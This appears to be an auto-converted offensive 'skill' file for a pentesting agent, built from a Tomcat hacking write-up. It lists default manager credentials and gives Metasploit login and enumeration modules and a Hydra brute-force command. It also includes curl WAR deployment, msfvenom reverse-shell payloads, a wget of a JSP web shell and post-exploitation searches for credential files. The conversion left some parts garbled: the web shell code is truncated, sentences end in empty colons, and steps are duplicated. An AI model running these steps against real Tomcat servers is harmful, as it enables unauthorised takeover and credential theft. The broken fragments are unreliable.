---
id: challenge-tomcat-bca7fa
name: Tomcat
description: To find the version of Apache Tomcat, a simple command can be executed: This will search for the term "Tomcat" in the documentation index page, revealing the version in the title tag of the HTML response.
category: web
triggers: [tomcat, xss, unknown]
tools: [curl, wget, file, hydra, git]
artifacts: [.xml, .txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-7ba36b3723a0
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Tomcat

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-7ba36b3723a0.json` (`TECH-DFE779FDDC0863CC`)
**Source validation:** `imported`

## When to use

- Tomcat
- xss
- Unknown

## Steps

### 1. **Version Identification**

To find the version of Apache Tomcat, a simple command can be executed: This will search for the term "Tomcat" in the documentation index page, revealing the version in the title tag of the HTML response.

```bash
curl -s http://tomcat-site.local:8080/docs/ | grep Tomcat
```

**Expected:** revealing the version in the title tag of the HTML response.

### 2. **Username Enumeration**

For Tomcat versions older than 6, it's possible to enumerate usernames through:

```bash
msf> use auxiliary/scanner/http/tomcat_enum
```

### 3. **Default Credentials**

The /manager/html directory is particularly sensitive as it allows the upload and deployment of WAR files, which can lead to code execution. This directory is protected by basic HTTP authentication, with common credentials being: admin:admin tomcat:tomcat admin: admin:s3cr3t tomcat:s3cr3t admin:tomcat These credentials can be tested using: Another notable directory is /manager/status, which displays the Tomcat and OS version, aiding in vulnerability identification.

```bash
msf> use auxiliary/scanner/http/tomcat_mgr_login
```

### 4. **Brute Force Attack**

To attempt a brute force attack on the manager directory, one can use: Along with setting various parameters in Metasploit to target a specific host.

```bash
hydra -L users.txt -P /usr/share/seclists/Passwords/darkweb2017-top1000.txt -f {target_ip} http-get /manager/html
```

### 5. Limitations

You will only be able to deploy a WAR if you have enough privileges (roles: admin, manager and manager-script). Those details can be find under _tomcat-users.xml_ usually defined in /usr/share/tomcat9/etc/tomcat-users.xml (it vary between versions) (see POST section).

```bash
# tomcat6-admin (debian) or tomcat6-admin-webapps (rhel) has to be installed

# deploy under "path" context path
curl --upload-file monshell.war -u 'tomcat:password' "http://localhost:8080/manager/text/deploy?path=/monshell"

# undeploy
curl "http://tomcat:Password@localhost:8080/manager/text/undeploy?path=/monshell"
```

### 6. MSFVenom Reverse Shell

1. Create the war to deploy: 2. Upload the revshell.war file and access to it (/revshell/):

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST= LPORT= -f war -o revshell.war
```

### 7. Manual method - Web shell

Create index.jsp with this content: You could also install this (allows upload, download and command execution): http://vonloesch.de/filebrowser.html

```bash
"; }
      }  catch(IOException e) {   e.printStackTrace();   }
   }
%>
```

### 8. Manual method - Web shell (command 2)

Create index.jsp with this content: You could also install this (allows upload, download and command execution): http://vonloesch.de/filebrowser.html

```bash
mkdir webshell
cp index.jsp webshell
cd webshell
jar -cvf ../webshell.war *
webshell.war is created
# Upload it
```

### 9. Manual Method 2

Get a JSP web shell such as this and create a WAR file:

```bash
wget https://raw.githubusercontent.com/tennc/webshell/master/fuzzdb-webshell/jsp/cmd.jsp
zip -r backup.war cmd.jsp
# When this file is uploaded to the manager GUI, the /backup application will be added to the table.
# Go to: http://tomcat-site.local:8180/backup/cmd.jsp
```

### 10. POST

Name of Tomcat credentials file is _tomcat-users.xml_ Other ways to gather Tomcat credentials:

```bash
find / -name tomcat-users.xml 2>/dev/null
```

### 11. POST (command 2)

Name of Tomcat credentials file is _tomcat-users.xml_ Other ways to gather Tomcat credentials:

```bash
msf> use post/multi/gather/tomcat_gather
msf> use post/windows/gather/enum_tomcat
```

### 12. MSFVenom Reverse Shell

1. Create the war to deploy: 2. Upload the revshell.war file and access to it (/revshell/):

```bash
msfvenom -p java/shell_reverse_tcp LHOST= LPORT= -f war -o revshell.war
```

## Placeholders to review

`LHOST`, `LPORT`, `GUI`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
